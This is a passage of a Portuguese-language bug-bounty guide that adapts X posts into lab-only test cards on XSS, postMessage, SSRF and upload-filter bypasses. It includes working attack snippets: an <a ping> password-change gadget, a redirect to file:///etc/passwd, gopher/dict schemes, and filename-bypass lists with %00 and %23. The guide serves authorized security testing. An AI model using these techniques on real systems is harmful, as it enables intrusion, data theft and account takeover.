**Armadilha e falso positivo.** Não apresente o caso como 'bypass de Akamai'. Se as aspas já forem encoded, o srcdoc não nasce.

**Fonte no X.** [@therceman — 15/06/2023 — post](https://x.com/therceman/status/1669416849560223755)

*Resumo fiel do post:* @therceman descreve valor refletido no src de um iframe com aspas duplas sem escape. O post cita um WAF no caminho e mostra um payload com srcdoc e unicode; usamos a tese srcdoc após quebrar o atributo, não a receita de 'vencer Akamai'.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 322. Busque no JS por addEventListener("message"): handlers de postMessage são sinks tão reais quanto innerHTML

**Categoria:** XSS e cliente

**Princípio e por que importa.** postMessage atravessa origens se o handler não valida event.origin e usa event.data em sinks. Achar o listener é o passo zero, antes de qualquer payload. A 336 aponta a metodologia mais ampla de testes de postMessage (artigo complementar). Esta é a busca textual concreta no bundle.

**Quando se aplica.** Em SPAs, widgets e integrações (Shopify, Salesforce, SSO) que conversam entre iframes ou popups.

**Como validar em alvo autorizado ou laboratório.** 1) No DevTools, busque addEventListener("message" e onmessage nos JS in-scope. 2) Leia se origin é checado. 3) No laboratório, envie um postMessage da sua origem com um canário se o handler for frouxo. 4) Não ataque usuários reais (veja também 388).

**Exemplo hipotético.** Hipótese: widget.js escuta message e faz innerHTML = data.html sem olhar origin. Do seu lab, um postMessage dispara o canário.

**Evidência e critério de sucesso.** O trecho do handler e o PoC local.

**Armadilha e falso positivo.** Listener que valida origin estritamente não é achado. A imagem do post não foi usada como fonte extra.

**Fonte no X.** [@therceman — 12/06/2023 — post](https://x.com/therceman/status/1668327778536787968)

*Resumo fiel do post:* @therceman: procure traços de handlers de postMessage em todos os JS, com a busca do browser por window.addEventListener("message". Inspecione esses eventos em busca de XSS potencial.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 323. Chaves do localStorage que refletem para o usuário logado transformam um XSS refletido em stored na origem

**Categoria:** XSS e cliente

**Princípio e por que importa.** O que o servidor não grava o browser às vezes grava. Uma chave (theme, draft, locale) lida após o login é persistência gratuita para um payload que antes só vivia na URL. Distinto da cadeia com login CSRF (321): aqui basta você, logado, gravar e recarregar.

**Quando se aplica.** Depois de achar um DOM XSS ou uma reflexão que também é escrita no LS.

**Como validar em alvo autorizado ou laboratório.** 1) No Application tab, liste as chaves após usar o app logado. 2) Veja quais voltam ao HTML/JS. 3) Grave um canário numa chave sua e recarregue. 4) Só o seu browser.

**Exemplo hipotético.** Hipótese: o draft do editor fica em LS.draft e o dashboard faz innerHTML = draft. Um canário sobrevive ao F5.

**Evidência e critério de sucesso.** A chave, o valor e a execução após reload.

**Armadilha e falso positivo.** LS de terceiros (analytics) pode estar fora do que o programa considera impacto. Descreva o sink real.

**Fonte no X.** [@therceman — 09/06/2023 — post](https://x.com/therceman/status/1667214811032109061)

*Resumo fiel do post:* @therceman: não esqueça de inspecionar entradas do localStorage; isso pode transformar XSS refletido/DOM em stored. Algumas chaves refletem para usuários logados e ali cabe o payload stored.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 324. Input que passa por JSON antes do HTML: < literal vira string; \u003c pode reaparecer como tag depois do parse

**Categoria:** XSS e cliente

**Princípio e por que importa.** A ordem filtro → JSON.stringify → JSON.parse → innerHTML decide se o unicode revive a tag. É o mesmo alfabeto de 294, mas o caminho (JSON intermediário) é o mecanismo. A 294 trata filtro que apaga <>. Esta documenta o hop JSON nomeado no post, com o contraste visual que o autor deu.

**Quando se aplica.** Quando sua entrada reaparece dentro de um <script type=application/json> ou de uma atribuição JS de objeto, e só depois vira HTML.

**Como validar em alvo autorizado ou laboratório.** 1) Envie <a e veja o JSON. 2) Envie \u003ca e veja o HTML final. 3) Canário na sua sessão.

**Exemplo hipotético.** Hipótese: o bootstrap da página tem window.__STATE__ = {"name":"\u003ci>c\u003c/i>"} e o React/Vue joga isso no DOM como <i>c</i>.

**Evidência e critério de sucesso.** O JSON bruto e o DOM final.

**Armadilha e falso positivo.** Se o app não faz parse+sink, \u003c permanece visível e inofensivo.

**Fonte no X.** [@therceman — 07/06/2023 — post](https://x.com/therceman/status/1666492338716262400)

*Resumo fiel do post:* @therceman: preste atenção a onde o input é injetado e como é renderizado. Exemplo: injetado num objeto JSON e depois processado por JS rumo ao HTML — <a vira {"<a"} (inofensivo), mas \u003ca no JSON vira <a no HTML.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 333. XSS num endpoint JSON: no Firefox, sufixar ;.html pode fazer o browser tratar a resposta como HTML

**Categoria:** XSS e cliente

**Princípio e por que importa.** Alguns browsers (historicamente o Firefox) interpretam um sufixo após ';' no path como um hint de conteúdo, ou o backend ignora o sufixo e devolve o mesmo JSON com um URL que o browser agora trata como HTML. É um truque de content-sniffing / path suffix, distinto de reflexão HTML clássica.

**Quando se aplica.** Quando um parâmetro seu aparece cru num JSON que o Content-Type protege contra execução.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o JSON com o canário visível e Content-Type application/json. 2) No Firefox de laboratório, peça o mesmo path com ;.html (e variantes). 3) Veja o tipo interpretado e se o canário executa. 4) Documente o browser e a versão.

**Exemplo hipotético.** Hipótese: GET /api/me?name=<i>c</i> devolve JSON. GET /api/me;.html?name=<i>c</i> no Firefox renderiza HTML e mostra o itálico.

**Evidência e critério de sucesso.** Os dois Content-Type/URLs e o print do Firefox.

**Armadilha e falso positivo.** Chrome pode não reproduzir. Relate como específico de browser, não como XSS universal.

**Fonte no X.** [@therceman — 31/05/2022 — post](https://x.com/therceman/status/1531700538370408450)

*Resumo fiel do post:* @therceman: se você descobriu XSS num endpoint com Content-Type JSON, abra no Firefox e acrescente ;.html — isso pode enganar o browser a servir a página como HTML e disparar o payload. Exemplo: /api/users → /api/users;.html.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 336. postMessage merece um método, não um payload aleatório: o autor publicou um braindump específico (artigo complementar)

**Categoria:** XSS e cliente

**Princípio e por que importa.** A 322 acha o listener. Esta ficha registra que existe um método explícito de teste (origem, data, wildcards, iframe/popup) documentado pelo autor no artigo ligado — complementar, não transcrito na íntegra aqui. Não inventamos os passos do blog. Usamos o tweet como convite a aplicar um método sistemático, e a 322/388 para o que o texto visível de outras fontes já sustenta.

**Quando se aplica.** Depois de achar listeners (322) e antes de declarar 'não tem XSS de postMessage'.

**Como validar em alvo autorizado ou laboratório.** 1) Liste os listeners (322). 2) Leia o braindump ligado e aplique no alvo autorizado os critérios que o artigo descreve. 3) Qualquer PoC fica no seu laboratório, com canário. 4) Se você não abrir o artigo, não afirme detalhes que só ele contém.

**Exemplo hipotético.** Hipótese: após ler o braindump, você testa origin='*' e data.html no listener que a 322 encontrou, no seu lab, e confirma ou descarta.

**Evidência e critério de sucesso.** O link do método + o PoC local, ou a declaração honesta de que o handler valida origin.

**Armadilha e falso positivo.** Citar o tweet como se ele já contivesse o checklist completo seria inventar fonte.

**Fonte no X.** [@Rhynorater — 11/10/2022 — post](https://x.com/Rhynorater/status/1579862639122989058)

*Resumo fiel do post:* @Rhynorater anuncia um braindump da sua metodologia de teste de postMessage, que lhe rendeu bugs em live hacking events, e liga https://rhynorater.github.io/postMessage-Braindump.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 343. XSS via POST ganha impacto — e deixa de exigir clique da vítima — se você o encadear com CSRF

**Categoria:** XSS e cliente

**Princípio e por que importa.** Um XSS que só vive num POST 'self' parece self-XSS. Se o endpoint não tem token CSRF, um formulário em origem alheia faz o browser da vítima logada enviar o POST e armazenar/refletir o payload — passa a ser stored/refletido com um clique em qualquer página, ou zero clique se couber num CSRF GET. Combina 283 (POST que vira GET / CSRF) com XSS, com o objetivo explícito de impacto e de reduzir interação.

**Quando se aplica.** Quando o sink XSS está num POST (comentário, perfil, mensagem) e o pedido não exige token ou outro desafio.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o XSS no POST da sua conta. 2) Remova o token e veja se o POST ainda grava. 3) Monte um HTML de laboratório que submeta o POST com o canário. 4) Use uma segunda conta/perfil seu como 'vítima'. 5) Não dispare isso contra pessoas reais.

**Exemplo hipotético.** Hipótese: POST /bio grava <i>c</i> e não checa CSRF. A página do seu lab publica o POST; a conta B logada no alvo, ao visitá-la, passa a exibir o canário no perfil.

**Evidência e critério de sucesso.** O POST sem token, o HTML CSRF do lab e a execução na conta B.

**Armadilha e falso positivo.** Com SameSite=Lax/Strict e token CSRF presente, a cadeia quebra. Relate o que de fato funcionou.

**Fonte no X.** [@NahamSec — 05/06/2017 — post](https://x.com/NahamSec/status/871792412754145280)

*Resumo fiel do post:* @NahamSec: pro-tip (pode ser velho para alguns) — encadeie o XSS (via POST) com um CSRF, se possível, para mostrar impacto melhor e sem interação do usuário.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 346. Pontos de reflexão de XSS não são só o parâmetro da URL: olhe cookies, headers, query e o body

**Categoria:** XSS e cliente

**Princípio e por que importa.** O sink pode ecoar o User-Agent, um cookie que você controla, um header custom ou um campo de formulário que nunca aparece na barra de endereço. Procurar só em ?q= deixa três famílias de reflexão sem teste. Checklist de superfície de reflexão, distinto dos encodings e dos sinks específicos (img, hidden, JSON).

**Quando se aplica.** Em qualquer feature em que você já controla algum input persistente ou transitório.

**Como validar em alvo autorizado ou laboratório.** 1) Para cada request da feature, liste o que você controla nas quatro famílias do post. 2) Coloque um canário único em cada uma, na sua sessão. 3) Busque o canário no HTML/JS seguinte. 4) Sem flood de BXSS contra terceiros (um canário seu basta).

**Exemplo hipotético.** Hipótese: o painel de logs do admin da sua instância de laboratório imprime o User-Agent; o cookie de preferência aparece no footer sem encoding.

**Evidência e critério de sucesso.** A família (cookie/header/query/body) e o recorte da reflexão.

**Armadilha e falso positivo.** Reflexão em header de resposta sem execução não é XSS. BXSS no UA de um suporte humano exige o cuidado da 267.

**Fonte no X.** [@4osp3l — 16/11/2024 — post](https://x.com/4osp3l/status/1857757307305652731)

*Resumo fiel do post:* @4osp3l: ao testar XSS, procure o ponto de reflexão — cookies, headers, query e parameter.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 354. IDN e truques Unicode encurtam domínios para XSS com limite de tamanho e também testam validação de URL/SSRF

**Categoria:** XSS e cliente

**Princípio e por que importa.** punycode e caracteres que colapsam para pontos ou barras deixam um host 'curto' o bastante para um filtro de length e, ao mesmo tempo, ambíguo para um validador de URL. O tweet sustenta três usos (XSS curto, URL, SSRF). Não inventamos os exemplos visuais do vídeo.

**Quando se aplica.** Quando o sink corta o hostname por tamanho, ou a allowlist compara strings de host.

**Como validar em alvo autorizado ou laboratório.** 1) Meça o limite. 2) Teste um host IDN seu (canário) mais curto que o ASCII equivalente. 3) Observe se o validador e o cliente HTTP concordam sobre o host. 4) Sem apontar para terceiros.

**Exemplo hipotético.** Hipótese: o filtro aceita 20 caracteres de host; um IDN seu cabe e resolve para o canário, enquanto example.com/path estourava o limite.

**Evidência e critério de sucesso.** O hostname usado, o length e o fetch/execução no seu lab.

**Armadilha e falso positivo.** Sem o vídeo, não afirmamos um mapeamento específico de caracteres além da tese nomeada.

**Fonte no X.** [@filedescriptor — 05/10/2020 — post](https://x.com/filedescriptor/status/1313053417753899008)

*Resumo fiel do post:* @filedescriptor anuncia um vídeo do @0xReconless sobre abusar de truques de IDN e Unicode para criar domínios curtos em XSS com limitação de comprimento, burlar validação de URL/SSRF e mais. O texto do tweet nomeia as teses; o detalhe do vídeo não foi transcrito.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 365. Leia os hosts permitidos na CSP: domínio ou bucket não reclamado, ou file hosting amplo, pode reabrir script-src

**Categoria:** XSS e cliente

**Princípio e por que importa.** script-src não é só 'unsafe-inline ausente'. Uma origem allowlisted que você controla (bucket dangling, GitHub pages abandonado, CDN de upload) é um JSONP/script à sua escolha. Distinto de 315 (JSONP num Google válido): aqui a origem em si é que é frágil (dangling ou excessivamente permissiva).

**Quando se aplica.** Ao ler o header Content-Security-Policy de um alvo onde você já tem XSS sem execução.

**Como validar em alvo autorizado ou laboratório.** 1) Extraia as origens de script-src e default-src. 2) Verifique se cada uma resolve e pertence a alguém. 3) Se um bucket/host estiver abandonado, reporte o dangling no contexto da CSP (sem tomar o recurso de terceiros de forma abusiva). 4) File hosting amplo (s3, gist raw) entra como impacto se você puder hospedar um JS canário lá dentro das regras do programa.

**Exemplo hipotético.** Hipótese: script-src inclui cdn-old.alvo.example, cujo CNAME de S3 está available. Combinado com um XSS de atributo, a CSP deixa de impedir o canário.

**Evidência e critério de sucesso.** A CSP, o estado do host e o XSS prévio se houver.

**Armadilha e falso positivo.** Não registre o bucket em seu nome para extorsão. O relatório descreve a abertura.

**Fonte no X.** [@0xw2w — 20/10/2019 — post](https://x.com/0xw2w/status/1185907446738493441)

*Resumo fiel do post:* @0xw2w: sempre verifique os sites permitidos na política CSP. Há chance de o domínio/bucket não ter sido reclamado ou de a CSP apontar para file hosting. O autor cita um caso em que a CSP apontava para um host específico (link no tweet).

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 366. XSS onde há CSP e não há CSRF: o atributo ping de um <a> faz POST e pode mudar senha ou estado sem script

**Categoria:** XSS e cliente

**Princípio e por que importa.** CSP pode impedir seu <script>, mas um markup permitido com ping= envia um POST same-origin, autenticado, para um endpoint sem CSRF — a cadeia XSS+CSRF da 343 sem precisar executar JS. É o gadget concreto (ping) para a situação CSP+no-CSRF, com o exemplo de troca de senha no próprio tweet.

**Quando se aplica.** Quando você tem HTML injection/XSS limitado pela CSP e os POSTs de estado não exigem token.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme a CSP e a ausência de CSRF num POST da sua conta (preferência, e-mail, não logo a senha). 2) Injete um <a ping=...> apontando para um endpoint reversível seu. 3) Se for demonstrar impacto de senha, use só a conta de laboratório e documente o reset. 4) Sem atingir terceiros.

**Exemplo hipotético.** Hipótese: a bio aceita <a ping=/settings/newsletter?opt=0>. Ao renderizar, o browser POSTa e desliga o opt-in da sua conta, apesar da CSP bloquear script.

**Evidência e critério de sucesso.** O HTML injetado, o POST gerado pelo ping e a mudança de estado na sua conta.

**Armadilha e falso positivo.** O exemplo /changepass do tweet é ilustrativo e destrutivo se usado em conta alheia. Comece por uma ação reversível.

**Fonte no X.** [@YogoshaOfficial — 03/06/2019 — post](https://x.com/YogoshaOfficial/status/1135476559371018240)

*Resumo fiel do post:* @YogoshaOfficial: se você acha XSS no domínio sem proteção CSRF e a CSP está ligada, tente o atributo ping da tag <a> no HTML5, que dispara um POST. Exemplo no post: <a href=... ping=/changepass?password=new_pwd/>.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 367. Em contextos LaTeX/TeX, \url{javascript:...} é um sink de URL tão real quanto href

**Categoria:** XSS e cliente

**Princípio e por que importa.** Renderizadores Markdown/LaTeX transformam \url{...} em link clicável. Se o scheme não é restringido a http(s), javascript: entra no href gerado. Sink de markup científico/documental, distinto dos href HTML comuns (312).

**Quando se aplica.** Em bios, READMEs, issues, wikis ou geradores de PDF que aceitam LaTeX/Markdown rico.

**Como validar em alvo autorizado ou laboratório.** 1) Envie \url{javascript:void(0)} (ou um canário http) no campo. 2) Inspecione o HTML/PDF gerado. 3) Só a sua sessão.

**Exemplo hipotético.** Hipótese: o README do wiki interno renderiza \url{javascript:void(0)} como <a href="javascript:void(0)">.

**Evidência e critério de sucesso.** O fonte gerado e o clique no seu lab.

**Armadilha e falso positivo.** O tweet é uma brincadeira de teste; não afirma que o X era vulnerável. Reproduza no alvo autorizado.

**Fonte no X.** [@intigriti — 01/03/2019 — post](https://x.com/intigriti/status/1101509684614320130)

*Resumo fiel do post:* @intigriti republica a dica de @EdOverflow: 'Just testing if Twitter is vulnerable: \url{javascript:alert(1)}.'

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 388. postMessage para window.opener/parent com origin '*' + página embeddável e SameSite fraco: o iframe lê o que era 'interno'

**Categoria:** XSS e cliente

**Princípio e por que importa.** origin '*' no postMessage torna qualquer embedder um ouvinte. Se a página ainda autentica dentro do iframe, os dados da sessão saem para a origem do iframe. A 322 acha o listener; a 336 aponta um método geral. Esta é uma cadeia concreta (opener/parent + '*' + embed + SameSite) escrita no tweet.

**Quando se aplica.** Em widgets, fluxos de integração e popups que conversam com o opener, especialmente marketplaces de apps.

**Como validar em alvo autorizado ou laboratório.** 1) Busque postMessage(..., "*") e usos de opener/parent (322). 2) Veja se a página permite iframe e se os cookies vão no contexto embedido. 3) Monte o iframe só no seu laboratório, com uma conta sua no alvo. 4) Não envie o link a usuários reais.

**Exemplo hipotético.** Hipótese: /integrations/status faz parent.postMessage({email}, "*") e é embeddável. Seu lab recebe o e-mail da conta A quando ela carrega o iframe autenticada.

**Evidência e critério de sucesso.** O trecho do JS, a ausência de frame-ancestors/XFO, o SameSite observado e a mensagem recebida no lab (PII mascarada).

**Armadilha e falso positivo.** As imagens do PoC não foram transcritas. Sem embed ou com origin estrito, a cadeia quebra.

**Fonte no X.** [@m359ah — 29/03/2026 — post](https://x.com/m359ah/status/2038218354549289199)

*Resumo fiel do post:* @m359ah descreve um caso de postMessage em integrações (Salesforce, Shopify etc.): o app faz window.opener.postMessage({name, value}, "*") e o equivalente com window.parent. Sem X-Frame-Options (ou com embed permitido) e com cookies ainda enviados por SameSite fraco, um atacante pode iframear a página e receber PII nessas mensagens. Há imagens de PoC; o padrão de código está no texto.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 391. Para stored XSS, uma ferramenta de callback (o post cita toxssin) mostra o que a sessão realmente expõe — use só a sua

**Categoria:** XSS e cliente

**Princípio e por que importa.** alert(1) prova execução; um callback controlado prova impacto (cookies acessíveis, DOM, origem). A diferença importa na triagem (357 analogamente ao SSRF cego). Não é um convite a um kit de ataque genérico. É a decisão de medir impacto na sua própria sessão stored.

**Quando se aplica.** Quando você já tem um stored XSS na sua conta e precisa descrever impacto além do popup.

**Como validar em alvo autorizado ou laboratório.** 1) Hospede ou use um receptor que só você lê. 2) Aponte o payload stored da sua conta para esse receptor. 3) Relate o que chegou (cookie HttpOnly ou não, fragmento de DOM) mascarado. 4) Não aponte para sessões de terceiros.

**Exemplo hipotético.** Hipótese: o XSS no comentário da sua conta envia document.domain e a ausência do cookie de sessão (HttpOnly) ao seu receptor — impacto honesto, sem sequestro alheio.

**Evidência e critério de sucesso.** O log do seu callback com dados da sua sessão.

**Armadilha e falso positivo.** Ferramentas desse tipo são dual-use. Usá-las contra usuários reais viola o programa e este guia.

**Fonte no X.** [@therceman — 14/07/2022 — post](https://x.com/therceman/status/1547624860901203970)

*Resumo fiel do post:* @therceman: você pode usar a ferramenta toxssin para testar stored XSS num alvo e ver o que pode ser sequestrado.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## SSRF e validação de impacto

### 303. Ponto ideográfico (。) e ponto percent-encoded (%2E) são outros 'dots' para testar allowlists de URL

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** Filtros que procuram o caractere '.' ASCII não vêem U+3002 nem %2E até depois de um decoder. O host efetivo pode mudar quando o parser normaliza esses pontos. Distinto de 269 (ğ que vira '?'): aqui o caractere em jogo é o separador de labels do hostname.

**Quando se aplica.** Em allowlists de redirect, webhook, preview ou SSRF que inspecionam o host como string.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme que https://seu-canario.lab é bloqueado. 2) Teste o host com 。 e com %2E nas posições de ponto, só contra um canário seu. 3) Veja o Location ou o fetch real. 4) Sem apontar para terceiros.

**Exemplo hipotético.** Hipótese: a allowlist exige sufixo .alvo.example; alvo。example ou alvo%2Eexample é aceito pelo validador e resolvido pelo cliente para outro destino que você controla.

**Evidência e critério de sucesso.** A URL enviada, a aceita e o destino efetivo no canário.

**Armadilha e falso positivo.** Nem todo parser trata U+3002 como ponto. Falta de efeito não é bypass.

**Fonte no X.** [@therceman — 21/09/2023 — post](https://x.com/therceman/status/1704818036773937393)

*Resumo fiel do post:* @therceman lista truques de ponto para casos de open redirect ou SSRF: (1) ideographic full stop — https://google。com; (2) ponto com URL-encode — https://google%2Ecom.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 327. SSRF que proíbe file:// direto às vezes segue um Location seu até file:/// — teste com evidência mínima no laboratório

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** O filtro do primeiro hop recusa file://, mas honra um HTTP seu. O segundo hop, já interno, segue o Location absoluto para um scheme perigoso. Distinto de 263 (aliases de localhost) e de 270 (hosts inalcançáveis): aqui o gadget é o seu próprio redirect para file://.

**Quando se aplica.** Quando um preview, PDF ou iframe do alvo busca URLs HTTP mas recusa file: e talvez recuse IPs internos.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme que file:/// direto é bloqueado. 2) Suba no seu laboratório um endpoint que só redireciona para um arquivo inofensivo que você controla no mesmo lab (não /etc/passwd de produção). 3) Peça ao app autorizado para buscar esse HTTP. 4) Se o conteúdo do arquivo de lab aparecer, o open-redirect hop está provado. 5) Não use isso para varrer o disco do programa.

**Exemplo hipotético.** Hipótese: o exportador de PDF recusa file:///etc/passwd mas busca https://seu-lab/redir?loc=file:///tmp/canary.txt e embute o texto do canário.

**Evidência e critério de sucesso.** O 403/erro no file direto, o Location do seu lab e o trecho do arquivo de laboratório no resultado.

**Armadilha e falso positivo.** O /etc/passwd do tweet é ilustração de classe, não um convite para ler senhas do host de produção.

**Fonte no X.** [@therceman — 03/01/2023 — post](https://x.com/therceman/status/1610160139486793729)

*Resumo fiel do post:* @therceman: use o próprio servidor respondendo Location para ler arquivos locais via SSRF quando o acesso direto a file é proibido. Mostra um PHP que faz header('Location: ' + loc) e um iframe apontando para esse open redirect com loc=file:///etc/passwd.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 357. SSRF cego sem impacto demonstrado costuma cair como informative — prove o que o servidor alcançou, não só o DNS

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** A 279 já separou lookup DNS de vulnerabilidade. Esta registra a consequência no bounty: sem leitura, sem scan interno demonstrável, sem cadeia, o ticket tende a informative. Calibra expectativa e esforço de PoC (gopher/dict/sftp na 359) antes de escrever o título 'SSRF crítico'.

**Quando se aplica.** Quando o Collaborator só toca DNS ou um HTTP vazio, sem corpo devolvido.

**Como validar em alvo autorizado ou laboratório.** 1) Tente um canário HTTP e um path inofensivo do próprio alvo. 2) Se só houver DNS, descreva isso ou não envie, conforme a política. 3) Não infle o título.

**Exemplo hipotético.** Hipótese: o campo website gera um hit DNS no seu canário e nenhum GET. Você não envia 'SSRF crítico para metadata'.

**Evidência e critério de sucesso.** O log do canário (só DNS versus DNS+HTTP com corpo).

**Armadilha e falso positivo.** Alguns programas pagam DNS-only como info. Outros não. Leia a policy.

**Fonte no X.** [@stokfredrik — 14/01/2021 — post](https://x.com/stokfredrik/status/1349652017619341313)

*Resumo fiel do post:* @stokfredrik: há grande chance de o report ser flagged como informative se nenhum impacto foi provado; um SSRF cego é tratado como 'meh'. Não odeie os jogadores, odeie o jogo.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 359. SSRF cego: gopher, dict e sftp são protocolos que o autor usou para sair do 'meh' e chegar a um PoC

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** O parser HTTP do primeiro hop às vezes aceita outros schemes no segundo. Demonstrar um handshake (dict, sftp) ou um pedido controlado (gopher) em serviço in-scope ou no seu lab prova que não foi só DNS (357, 279). O post nomeia os três protocolos. Não reproduzimos receitas de exploração de Redis/memcached via gopher — só a ideia de variar o scheme para evidenciar alcance.

**Quando se aplica.** Quando o SSRF HTTP básico não devolve corpo, mas o servidor claramente faz o pedido.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o fetch HTTP no seu canário. 2) No laboratório autorizado, teste schemes que o post cita, apontando para um serviço que você controla ou para um porto in-scope inofensivo. 3) Pare na evidência de alcance. 4) Sem weaponizar filas internas.

**Exemplo hipotético.** Hipótese: dict://seu-lab:11111 gera um banner no log do seu serviço; isso mostra que o backend fala mais do que HTTP, sem tocar no Redis de produção.

**Evidência e critério de sucesso.** O scheme, o log do serviço seu e a ausência de dump interno.

**Armadilha e falso positivo.** Gopher contra Redis/memcached de produção pode ser destrutivo. Não é o PoC mínimo.

**Fonte no X.** [@Yassineaboukir — 15/02/2019 — post](https://x.com/Yassineaboukir/status/1096457385969967105)

*Resumo fiel do post:* @Yassineaboukir: passou cerca de quatro horas construindo um PoC decente para um SSRF cego e conseguiu alavancar gopher, dict e sftp antes de escrever o relatório.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 363. Geradores de PDF parseiam HTML e puxam recursos externos: SSRF e XSS cabem no mesmo recurso, não só no iframe

**Categoria:** SSRF e validação de impacto

**Princípio e por que importa.** A 262 isolou iframe em PDF como vetor de SSRF. Esta fala do parser completo (img, script, CSS) como família de sinks no mesmo tipo de feature. Não repetimos só o iframe. Olhamos qualquer inclusão externa na renderização do PDF.

**Quando se aplica.** Em exportar fatura, recibo, relatório, crachá ou 'salvar como PDF'.

**Como validar em alvo autorizado ou laboratório.** 1) Injete no campo que vai ao PDF um <img src=seu-canario> (e, se o HTML passar, um canário de markup). 2) Gere o PDF da sua conta. 3) Veja o hit no canário e se o markup sobreviveu no PDF. 4) Sem apontar para metadata cloud de terceiros.

**Exemplo hipotético.** Hipótese: o campo 'notas da fatura' aceita HTML; o PDF dispara GET no seu canário e, no visor, mostra um link javascript: inerte ou ativo conforme o renderer.

**Evidência e critério de sucesso.** O PDF, o HTML fonte e o log do canário.

**Armadilha e falso positivo.** Muitos renderers bloqueiam JS no PDF. SSRF via <img> ainda pode valer sozinho.

**Fonte no X.** [@TakSec — 26/06/2023 — post](https://x.com/TakSec/status/1673405935539335169)

*Resumo fiel do post:* @TakSec: geradores de PDF são propensos a SSRF e XSS pela complexidade do parse de HTML; a inclusão de recursos externos como imagens e JS durante a geração cria vulnerabilidades.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Uploads, cache, CORS e outros vetores

### 309. Lista de truques de extensão (html., %00, %23, tar.gz#file.html) quando o filtro de upload olha o sufixo

**Categoria:** Uploads, cache, CORS e outros vetores

**Princípio e por que importa.** O validador e o filesystem/servidor de estáticos discordam sobre onde termina o nome. Ponto extra, encoding, NUL, fragmento e nomes compostos mudam a extensão efetiva. A 074 cobre traversal no filename. Esta é lista de manipulação de extensão contra o filtro, sem path ../.

**Quando se aplica.** Em uploads que rejeitam .html/.htm/.svg mas aceitam outras extensões.

**Como validar em alvo autorizado ou laboratório.** 1) Envie um HTML inofensivo (canário) com o nome limpo — deve falhar se o filtro existir. 2) Reteste as variantes do post, uma a uma, na sua conta. 3) Baixe ou abra o que foi servido e veja o Content-Type. 4) Sem overwrite de arquivos de outros usuários.

**Exemplo hipotético.** Hipótese: avatar.html é rejeitado; avatar.html%00.png é salvo e servido como text/html no seu perfil.

**Evidência e critério de sucesso.** O nome enviado, o nome gravado e o Content-Type ao reabrir o arquivo.

**Armadilha e falso positivo.** Alguns storages normalizam o nome. Não use %00 para corromper o storage de produção além do necessário para a evidência mínima.

**Fonte no X.** [@therceman — 12/09/2023 — post](https://x.com/therceman/status/1701658029928694235)

*Resumo fiel do post:* @therceman lista bypasses de filtro de upload: file.html. / file.htm%6C / file.html; / file.html%00 / %20 / %23 / barra / %0d%0a / %2500 / %252e / file..html / file.tar.gz#file.html.

